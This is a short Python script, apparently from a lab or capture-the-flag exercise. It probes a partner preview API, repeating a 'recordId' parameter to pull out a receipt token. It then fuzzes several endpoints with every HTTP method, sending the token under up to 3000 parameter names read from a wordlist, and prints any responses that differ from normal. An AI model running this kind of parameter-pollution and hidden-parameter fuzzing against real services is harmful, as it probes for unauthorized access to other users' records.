from lib import *
import re,urllib.parse as U
s=sess()
P='/api/partners/atlas/preview'
t=req(s,'GET',P+'?recordId=rec-104&recordId=rec-eclipse-772').json()['receipt']
keys=[w.strip() for w in open('params.txt',encoding='latin1') if w.strip()][:3000]+['receipt','previewReceipt','token']
body={k:t for k in keys}
def norm(x): return re.sub(r'"receipt":"[^"]+"','',x)
for p in [P+'?recordId=rec-104&recordId=rec-eclipse-772',P+'?recordId=rec-eclipse-772',P+'?recordId=rec-104','/api/documents','/api/records','/api/session','/api/overview','/api/workflows','/api/activity','/healthz']:
    b=req(s,'GET',p)
    for m in ['GET','POST','PUT','PATCH','DELETE']:
        r=req(s,m,p,json=body)
        if norm(r.text)!=norm(b.text) or r.status_code!=b.status_code: print(m,p,r.status_code,r.text[:200])
for v in [t,U.quote(t)]:
    r=req(s,'GET',P+'?recordId='+U.quote(t)); print('recid=tok',r.status_code,r.text[:200])
    r=req(s,'GET',P+'?recordId=rec-104&recordId='+U.quote(t)); print('hpp tok',r.status_code,r.text[:200])
